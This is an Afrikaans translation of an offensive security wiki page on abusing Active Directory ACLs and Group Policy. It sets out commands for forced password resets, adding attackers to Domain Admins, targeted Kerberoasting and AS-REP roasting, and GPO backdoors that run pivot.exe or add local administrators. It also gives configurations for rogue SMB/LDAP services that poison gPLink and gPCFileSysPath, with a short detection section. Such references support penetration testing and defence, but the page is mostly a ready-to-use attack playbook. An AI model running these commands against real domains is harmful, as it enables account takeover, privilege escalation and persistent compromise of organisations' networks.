# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Misbruik van Active Directory-ACL's/ACE's

{{#include ../../../banners/hacktricks-training.md}}

**Hierdie bladsy is hoofsaaklik ’n opsomming van die tegnieke in** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **en** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Vir meer besonderhede, kyk na die oorspronklike artikels.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Vir misbruik van ACL's vir geskrapte voorwerpe en heraktivering van rekeninge, sien [Heraktivering vanuit die AD-herwinningsdrom](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**GenericAll-regte op gebruiker**

Hierdie voorreg gee ’n aanvaller volle beheer oor ’n teikengebruikersrekening. Sodra `GenericAll`-regte met die `Get-ObjectAcl`-opdrag bevestig is, kan ’n aanvaller:

- **Verander die teiken se wagwoord**: Met `net user <username> <password> /domain` kan die aanvaller die gebruiker se wagwoord terugstel.
- Vanaf Linux kan jy dieselfde oor SAMR met Samba `net rpc` doen:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **As die rekening gedeaktiveer is, verwyder die UAC-vlag**: `GenericAll` laat jou toe om `userAccountControl` te wysig. Vanaf Linux kan BloodyAD die `ACCOUNTDISABLE`-vlag verwyder:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Gerigte Kerberoasting**: Ken ’n SPN aan die gebruiker se rekening toe om dit kwesbaar vir Kerberoasting te maak, en gebruik dan Rubeus en targetedKerberoast.py om die TGT-hashes (ticket-granting ticket) te onttrek en te probeer kraak.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **Gerigte ASREPRoasting**: Deaktiveer voorafstawing vir die gebruiker, wat die rekening kwesbaar vir ASREPRoasting maak.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Skadubewyse / Key Credential Link**: Met `GenericAll` op ’n gebruiker kan jy ’n sertifikaatgebaseerde bewys byvoeg en as daardie gebruiker aanmeld sonder om hul wagwoord te verander. Sien:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**GenericAll-regte op groep**

Hierdie voorreg laat ’n aanvaller toe om groeplidmaatskappe te manipuleer as hulle `GenericAll`-regte op ’n groep soos `Domain Admins` het. Nadat die groep se onderskeidende naam met `Get-NetGroup` geïdentifiseer is, kan die aanvaller:

- **Voeg hulself by die Domain Admins-groep**: Dit kan met direkte opdragte gedoen word, of deur modules soos Active Directory of PowerSploit te gebruik.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Vanaf Linux kan jy ook BloodyAD gebruik om jouself by enige groepe te voeg wanneer jy GenericAll-/Write-lidmaatskapregte daaroor het. As die teikengroep genestel is in “Remote Management Users”, kry jy onmiddellik WinRM-toegang op gashere wat daardie groep erken:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write op rekenaar/gebruiker**

As jy hierdie voorregte op ’n rekenaarvoorwerp of gebruikersrekening het, kan jy:

- **Kerberos-hulpbron-gebaseerde beperkte delegering**: Maak dit moontlik om ’n rekenaarvoorwerp oor te neem.
- **Skadubewyse**: Gebruik hierdie tegniek om jou as ’n rekenaar- of gebruikersrekening voor te doen deur die voorregte vir die skep van skadubewyse uit te buit.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Skuif ’n voorwerp na OU-toestemmings wat geërf word

’n Aanvalspad kan **skuifregte oor ’n rekening** kombineer met **skryfregte wat van ’n bestemmings-OU geërf word**, selfs wanneer geen van die prinsipale aanvanklik die rekening se sensitiewe eienskappe kan wysig nie. Verifieer die bronobjek se skuiftoestemmings en `CreateChild` op die bestemming, skuif die objek en kontroleer daarna weer die effektiewe DACL. Byvoorbeeld, powerview.py se `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` skuif die gebruiker; ’n beheerde groep met geërfde `GenericWrite` op daardie OU kan dan ’n [skadugeloofsbrief](shadow-credentials.md) byvoeg. Die skuif skep nie op sigself die geërfde reg nie.<sup>[[18]](#references)</sup>

As jy `GenericAll` op ’n OU het, maar geen geskikte geërfde ACE nie, kan `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` een vir die afstammelinge daarvan byvoeg. Toets die teikenrekening afsonderlik: **Erfenis is vir AdminSDHolder-beskermde rekeninge gedeaktiveer**, dus kan ’n OU-ACE gewone gebruikers raak, maar nie op ’n beskermde gebruiker van toepassing wees nie. Sien [AdminSDHolder en SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

’n Afsonderlike misbruikroete bestaan wanneer ’n bevoorregte geskeduleerde opruimingskrip OU’s kies op grond van ACE’s wat deur ’n aanvaller beïnvloed kan word, en dan `Set-ADObject -Clear adminCount` **en** `$acl.SetAccessRuleProtection($False, $False)` op hul afstammelinge uitvoer. As jy die OU se DACL kan wysig, ken die groep wat deur die skrip nagegaan word die vereiste `ExtendedRight`- of `GenericAll`-ACE toe; verifieer afsonderlik dat jy die taak kan uitvoer. Die bevoorregte taak kan dan erfenis op ’n voorheen beskermde rekening herstel, sodat die OU-ACE van toepassing kan wees. Bevestig die presiese skrip, snellertoestemming en gevolglike DACL; die skoonmaak van `adminCount` alleen aktiveer nie erfenis weer nie, en SDProp kan rekeninge wat in beskermde groepe bly, weer beskerm.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty op ’n groep**

As ’n gebruiker `WriteProperty`-regte op alle objekte vir ’n spesifieke groep het (bv. `Domain Admins`), kan hulle:

- **Hulself by die Domain Admins-groep voeg**: Dit kan gedoen word deur die `net user`- en `Add-NetGroupUser`-opdragte te kombineer. Hierdie metode maak voorregte-eskalasie binne die domein moontlik.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (selflidmaatskap) op ’n groep**

Hierdie voorreg stel aanvallers in staat om hulself by spesifieke groepe, soos `Domain Admins`, te voeg deur opdragte te gebruik wat groep-lidmaatskap direk manipuleer. Die volgende reeks opdragte maak dit moontlik om jouself by te voeg:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (selflidmaatskap)**

Hierdie soortgelyke voorreg stel aanvallers in staat om hulself direk by groepe te voeg deur groepseienskappe te wysig, indien hulle die `WriteProperty`-reg op daardie groepe het. Hierdie voorreg kan bevestig en uitgeoefen word met:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

As jy die `ExtendedRight` op ’n gebruiker vir `User-Force-Change-Password` het, kan jy wagwoorde terugstel sonder om die huidige wagwoord te ken. Hierdie reg en die uitbuiting daarvan kan met PowerShell of alternatiewe opdragreëlnutsgoed geverifieer word. Dit bied verskeie maniere om ’n gebruiker se wagwoord terug te stel, insluitend interaktiewe sessies en enkelreël-opdragte vir nie-interaktiewe omgewings. Die opdragte wissel van eenvoudige PowerShell-aanroepe tot die gebruik van `rpcclient` op Linux, wat die veelsydigheid van aanvalspaaie demonstreer.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner op ’n groep**

As ’n aanvaller ontdek dat hulle `WriteOwner`-regte oor ’n groep het, kan hulle die eienaarskap van die groep na hulself verander. Dit het veral groot impak wanneer die betrokke groep `Domain Admins` is, aangesien ’n verandering van eienaarskap groter beheer oor groepkenmerke en -lidmaatskap moontlik maak. Die proses behels die identifisering van die korrekte objek met `Get-ObjectAcl` en die gebruik van `Set-DomainObjectOwner` om die eienaar te verander, hetsy met ’n SID of naam.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite op gebruiker**

Hierdie toestemming stel ’n aanvaller in staat om gebruiker-eienskappe te verander. Met spesifieke `GenericWrite`-toegang kan die aanvaller die pad na ’n gebruiker se aanmeldingskrip verander sodat ’n kwaadwillige skrip uitgevoer word wanneer die gebruiker aanmeld. Dit word bereik deur die `Set-ADObject`-opdrag te gebruik om die `scriptpath`-eienskap van die teikengebruiker by te werk sodat dit na die aanvaller se skrip verwys.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

’n Meer beperkte `WriteProperty`-ACE wat tot die gebruiker se [`scriptPath`-kenmerk](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e) beperk is, kan voldoende wees; `GenericWrite` is nie nodig nie. Kombineer daardie kenmerkreg met ’n skryfbare skrip in die domein se `SYSVOL\<domain>\scripts`- of `NETLOGON`-boom, en bepaal dan of die teikengebruiker waarskynlik sal aanmeld en die skrip sal bereik. Die skrip loop tydens aanmelding in daardie gebruiker se konteks. Gaan die effektiewe AD- en lêer-/deel-ACL’s afsonderlik na; ’n ooreenstemmende Allow-ACE of ’n skryfbare gids alleen bewys nie dat die volledige pad bestaan nie.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite op groep**

Met hierdie voorreg kan aanvallers groeplidmaatskap manipuleer, byvoorbeeld deur hulself of ander gebruikers by spesifieke groepe te voeg. Dit behels die skep van ’n geloofsbriefelement, die gebruik daarvan om gebruikers by ’n groep te voeg of daaruit te verwyder, en die verifiëring van die lidmaatskapveranderinge met PowerShell-opdragte.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Vanuit Linux kan Samba `net` lede byvoeg/verwyder wanneer jy `GenericWrite` op die groep het (nuttig wanneer PowerShell/RSAT nie beskikbaar is nie):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## <span class="translation-source-anchor" id="writedacl--writeowner"></span>**SkryfDACL + SkryfEienaar**

Deur ’n AD-objek te besit en `WriteDACL`-voorregte daarop te hê, kan ’n aanvaller aan homself `GenericAll`-voorregte oor die objek toeken. Dit word bereik deur ADSI-manipulasie, wat volle beheer oor die objek en die vermoë om sy groeplidmaatskap te verander moontlik maak. Ten spyte hiervan bestaan daar beperkings wanneer hierdie voorregte met die Active Directory-module se `Set-Acl`- / `Get-Acl`-cmdlets uitgebuit word.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Vinnige oorneemaksie met WriteDACL/WriteOwner (PowerView)

Wanneer jy `WriteOwner` en `WriteDacl` oor ’n gebruiker- of diensrekening het, kan jy volle beheer verkry en die wagwoord daarvan met PowerView terugstel sonder om die ou wagwoord te ken:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Jy moet dalk eers die eienaar na jouself verander as jy slegs `WriteOwner` het:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Valideer toegang met enige protokol (SMB/LDAP/RDP/WinRM) nadat die wagwoord teruggestel is.

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replikasie op die domein (DCSync)**

Die DCSync-aanval benut spesifieke replikasietoestemmings op die domein om ’n domeinbeheerder na te boots en data, insluitend gebruikersbewyse, te sinkroniseer. Hierdie kragtige tegniek vereis toestemmings soos `DS-Replication-Get-Changes`, wat aanvallers in staat stel om sensitiewe inligting uit die AD-omgewing te onttrek sonder direkte toegang tot ’n domeinbeheerder.<sup>[[5]](#references)</sup> [**Kom hier meer te wete oor die DCSync-aanval.**](../dcsync.md)

## GPO-delegering <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>GPO-delegering

Gedelegeerde toegang om Groepbeleidsobjekte (GPO's) te bestuur, kan aansienlike sekuriteitsrisiko's inhou. As 'n gebruiker soos `offense\spotless` byvoorbeeld GPO-bestuursregte gedelegeer word, kan hulle voorregte soos **WriteProperty**, **WriteDacl** en **WriteOwner** hê. Hierdie toestemmings kan vir kwaadwillige doeleindes misbruik word, soos met PowerView geïdentifiseer: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>GPO-toestemmings opsom

Om verkeerd gekonfigureerde GPO's te identifiseer, kan PowerSploit se cmdlets aan mekaar geskakel word. Dit maak dit moontlik om GPO's te ontdek wat 'n spesifieke gebruiker mag bestuur: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Rekenaars waarop 'n gegewe beleid toegepas is**: Dit is moontlik om vas te stel op watter rekenaars 'n spesifieke GPO van toepassing is, wat help om die omvang van moontlike impak te verstaan. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Beleide wat op 'n gegewe rekenaar toegepas is**: Om te sien watter beleide op 'n bepaalde rekenaar toegepas word, kan opdragte soos `Get-DomainGPO` gebruik word.

**OE's waarop 'n gegewe beleid toegepas is**: Organisatoriese eenhede (OE's) wat deur 'n gegewe beleid geraak word, kan met `Get-DomainOU` geïdentifiseer word.

Jy kan ook die nutsmiddel [**GPOHound**](https://github.com/cogiceo/GPOHound) gebruik om GPO's op te som en probleme daarin te vind.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Misbruik GPO – New-GPOImmediateTask

Verkeerd gekonfigureerde GPO's kan uitgebuit word om kode uit te voer, byvoorbeeld deur 'n onmiddellike geskeduleerde taak te skep. Dit kan gedoen word om 'n gebruiker by die plaaslike administrateursgroep op geraakte masjiene te voeg, wat voorregte aansienlik verhoog:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>GroupPolicy-module – misbruik GPO

Die GroupPolicy-module maak, indien dit geïnstalleer is, die skep en skakeling van nuwe GPO's moontlik, asook die instelling van voorkeure soos registerwaardes om agterdeure op geraakte rekenaars uit te voer. Hierdie metode vereis dat die GPO opgedateer word en dat 'n gebruiker by die rekenaar aanmeld sodat dit uitgevoer kan word:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse – misbruik GPO

SharpGPOAbuse bied 'n manier om bestaande GPO's te misbruik deur take by te voeg of instellings te wysig, sonder dat nuwe GPO's geskep hoef te word. Hierdie nutsmiddel vereis dat bestaande GPO's gewysig word, of dat RSAT-nutsmiddels gebruik word om nuwes te skep voordat veranderinge toegepas word:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Dwing beleidsopdatering af

GPO's word gewoonlik ongeveer elke 90 minute opgedateer. Om hierdie proses te bespoedig, veral nadat 'n verandering aangebring is, kan die opdrag `gpupdate /force` op die teikenrekenaar gebruik word om 'n onmiddellike beleidsopdatering af te dwing. Hierdie opdrag verseker dat enige wysigings aan GPO's toegepas word sonder om vir die volgende outomatiese opdateringsiklus te wag.

### <span class="translation-source-anchor" id="under-the-hood"></span>Onder die kap

By inspeksie van die geskeduleerde take vir 'n gegewe GPO, soos die `Misconfigured Policy`, kan die byvoeging van take soos `evilTask` bevestig word. Hierdie take word geskep deur skrifte of opdragreëlnutsmiddels wat daarop gemik is om stelselgedrag te wysig of voorregte te eskaleer.

Die taakstruktuur, soos getoon in die XML-konfigurasielêer wat deur `New-GPOImmediateTask` gegenereer word, beskryf die besonderhede van die geskeduleerde taak – insluitend die opdrag wat uitgevoer moet word en die snellers daarvan. Hierdie lêer wys hoe geskeduleerde take binne GPO's gedefinieer en bestuur word, en bied 'n metode om arbitrêre opdragte of skrifte as deel van beleidsafdwinging uit te voer.

### <span class="translation-source-anchor" id="users-and-groups"></span>Gebruikers en groepe

GPO’s laat ook toe dat gebruikers- en groeplidmaatskappe op teikenstelsels gemanipuleer word. Deur die Users and Groups-beleidlêers direk te wysig, kan aanvallers gebruikers by bevoorregte groepe voeg, soos die plaaslike `administrators`-groep. Dit is moontlik deur die delegering van GPO-bestuurtoestemmings, wat die wysiging van beleidlêers toelaat om nuwe gebruikers in te sluit of groeplidmaatskappe te verander.

Die XML-konfigurasielêer vir Users and Groups beskryf hoe hierdie veranderinge geïmplementeer word. Deur inskrywings by hierdie lêer te voeg, kan spesifieke gebruikers verhoogde voorregte op geaffekteerde stelsels kry. Hierdie metode bied ’n direkte manier om voorregte deur GPO-manipulasie te eskaleer.

Vir sekuriteitsinstellings soos plaaslike groeplidmaatskap en gebruikersregte, ondersoek ook die toegepaste GPO-sjabloon by `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` en die ACL van die `SecEdit`-gids. ’n Skryfbare gids of lêer is ’n leidraad vir ondersoek: effektiewe SYSVOL-deeltoegang, weierings- en oorgeërfde ACL’s, die toestemmings van die Group Policy-houer, beleidomvang en kliëntverversing bepaal steeds of ’n verandering in werking kan tree. Lidmaatskap van ’n groep met die naam “GPO Managers” alleen bewys nie dat wysigingsregte bestaan nie. [Microsoft dokumenteer hierdie sjabloonpad en die skeiding tussen die Group Policy-houer en -sjabloon.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Daarbenewens kan verdere metodes om kode uit te voer of volharding te handhaaf, soos die benutting van aanmeld-/afmeldskripte, die wysiging van registersleutels vir outomatiese uitvoering, die installering van sagteware via .msi-lêers, of die wysiging van dienskonfigurasies, ook oorweeg word. Hierdie tegnieke bied verskeie maniere om toegang te behou en teikenstelsels te beheer deur GPO’s te misbruik.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Herleiding van GPC/GPT-opvraging na geverifieerde skelm dienste

’n GPO bestaan uit ’n LDAP-**Group Policy Container (GPC)** met metadata en ’n SMB-gehuisvesde **Group Policy Template (GPT)** met die beleidlêers. Tydens verversing volg die kliënt die houer se `gPLink`, lees die verwysde GPC en sy `gPCFileSysPath`, en laai dan die GPT vanaf daardie UNC-pad af. Gevolglik kan skryftoegang tot óf die GPC self óf die `gPLink` van ’n OU, Site of Domain omgeskakel word na bevoorregte beleidsverwerking.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>`gPCFileSysPath`-vergiftiging met GPOddity

As die beheerde prinsipal na die teiken-GPC kan skryf (direk of deur **NTLM-relay na LDAP**), vervang `gPCFileSysPath` met ’n UNC-pad wat deur die aanvaller gehuisves word. [GPOddity](https://github.com/synacktiv/GPOddity) outomatiseer die LDAP-verandering en lewer ’n kwaadwillige GPT met modulegebaseerde beleidslêers of ’n Immediate Task wat die Group Policy-kliënt uitvoer as `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

’n Anonieme SMB-deel of een wat nie geloofsbriewe vereis nie, is nie voldoende op huidige Windows-kliënte nie: SMB Secure Negotiate vereis bewys dat verifikasie geslaag het, dus moet die skelm diens die domeinidentiteit bekragtig, die SMB-sessiesleutel aflei en sy antwoorde korrek onderteken. Stel GPOddity in ingebedde modus op met ’n beheerde masjienrekening en sy dienssleutel, en kies dan ’n rekenaar- of gebruikerskant-loonvrag in die `[COMMANDS]`-afdeling.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Randgeval vir gebruikers-GPO’s:** ná MS16-072 skep Windows steeds twee SMB2-sessies in dieselfde **TCP-verbinding**: die gebruikersessie lees `GPT.INI`, en daarna lees die rekenaarrekeningsessie die effektiewe konfigurasie, soos `ScheduledTasks.xml`. ’n Skelm bediener moet dus verifikasietoestand, sessiesleutels en ondertekeningsleutels volgens SMB2-`SessionId` indekseer, nie net volgens sok nie. Die Scapy-vurk wat in GPOddity/OUned ingebed is, implementeer dit deur middel van `SMBStreamSocketMultiplexing` en ’n multiplexingbewuste `SMBServer`; Impacket-/Scapy-bedieners met ’n enkele sessie hergebruik andersins die verkeerde ondertekeningstoestand en faal met gebruikersbeleide.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>`gPLink`-vergiftiging met OUned

Met `WriteGPLink`, `GenericWrite` of soortgelyke beheer oor ’n OU, Site of Domain, kan ’n aanvaller ’n skakel byvoeg waarvan die GPC-DN deur ’n aanvallerbeheerde LDAP-gasheer bedien word. Hierdie primitief is oorspronklik deur Petros Koutroumpis aangebied; [OUned](https://github.com/synacktiv/OUned) outomatiseer die LDAP-skryfbewerking en die kwaadwillige GPC/GPT-ketting.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Die slagoffer staaf eers by die skelm LDAP-diens en ontvang ’n GPC waarvan `gPCFileSysPath` na die skelm SMB-diens wys; daarna staaf dit by SMB en pas die verskafte GPT toe. OUned benodig dus ’n rekening met ’n LDAP-SPN, ’n masjienrekening met ’n HOST-SPN vir SMB (dieselfde masjienrekening kan albei vervul), en DNS-resolusie of omgekeerde aanstuur wat poorte 389 en 445 na die operateur se gasheer stuur.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

OUned se ingebedde Scapy-LDAP-bediener valideer Kerberos/SPNEGO met die werklike beheerde dienssleutel en bedien arbitrêre GPC-data vanaf JSON. Die leë JSON-sleutel stel rootDSE voor, `base64:`-voorvoegsels dui binêre waardes aan, en die bediener ondersteun byvoeg-, skrap-, wysig- en soekbewerkings, plus `BASE`-, `LEVEL`- en `SUBTREE`-soektogte; dit kan sonder beskerming, met integriteit of met vertroulikheid onderhandel. Dit maak die diens herbruikbaar wanneer ’n ander Windows-komponent ’n aanvallerbeheerde LDAP-verwysing volg, maar op geverifieerde LDAP aandring.<sup>[[15]](#references)</sup>

Moenie aanneem dat die sinkronisering van ’n rekeningwagwoord na ’n skyndomein elke Kerberos-sleutel reproduseer nie: RC4 word uit die wagwoord afgelei, terwyl AES-string-na-sleutel ook ’n sout gebruik wat van die prinsipaal se gasheernaam/domein afgelei word. Deur die werklike AES-sleutel van die rekening aan `KerberosSSP` te verskaf, hoef RC4 nie afgedwing te word deur ’n waarneembare verandering aan die masjienrekening se selfskryfbare `msDS-SupportedEncryptionTypes` nie.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Opsporingsaanwysers

Korreleer veranderinge aan `gPCFileSysPath` of `gPLink` met GPO-weergaweveranderinge en nuwe Immediate/Scheduled Task-XML. Ondersoek skakels na onverwagte naamkontekste, UNC-gashere buite die goedgekeurde DC/SYSVOL-stel, DNS-rekords wat masjienrekeningname herlei, LDAP/CIFS-dienskaartjies vir ongewone masjienrekeninge, en veranderinge aan `msDS-SupportedEncryptionTypes` wat RC4 aktiveer.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Skakeldomein-werfkoppelings vanaf ’n kind-DC

AD-werfobjekte is in die boswye Configuration-benamingskonteks, nie in ’n domein-OU nie. As jy **SYSTEM op ’n skryfbare kinddomein-DC** beheer, kan jy ’n werf se `gPLink` deur daardie DC se plaaslike Configuration-replika skryf. ’n GPO wat in die kinddomein gehuisves word, kan dan rekenaars in ander domeine bereik wat op die werf geleë is, insluitend ’n worteldomein-DC. Dit berus nie op die inspuiting van SID’s oor die vertrouensverhouding nie. Dit verskil van ’n gedelegeerde `WriteGPLink`-ACE op die werf: ’n kinddomeinadministrateur se token alleen is nie die vereiste sekuriteitskonteks nie.<sup>[[19]](#references)[[20]](#references)</sup>

Bepaal die teiken-DC se werf met `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Berei ’n kinddomein-GPO voor met ’n **rekenaarkant-** handeling, soos die Onmiddellike taak wat [hierbo](#abuse-gpo---new-gpoimmediatetask) beskryf word. GroupPolicyBackdoor kan ’n taak met ’n rekenaarnaamfilter invoeg, wat beperk watter gashere op die werf dit uitvoer.<sup>[[20]](#references)[[22]](#references)</sup> Bevestig dat die teikenrekenaar **Lees** - en **Pas Groepbeleid toe** -regte op die kinddomein-GPO het en dit via LDAP en SMB by sy GPC/GPT kan uitkom.<sup>[[20]](#references)[[24]](#references)</sup>

Rig vanuit ’n dop wat as SYSTEM loop **op die kind-DC** `New-GPLink` met `-Server` op dieselfde DC. Sonder hierdie oorheersing kan die cmdlet ’n ander DC kontak, waar die kind-DC se plaaslike SYSTEM-SID geen gesag het om na die werf te skryf nie. Spesifiseer `-Domain` sodat die cmdlet die GPO in die kinddomein kan opspoor.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
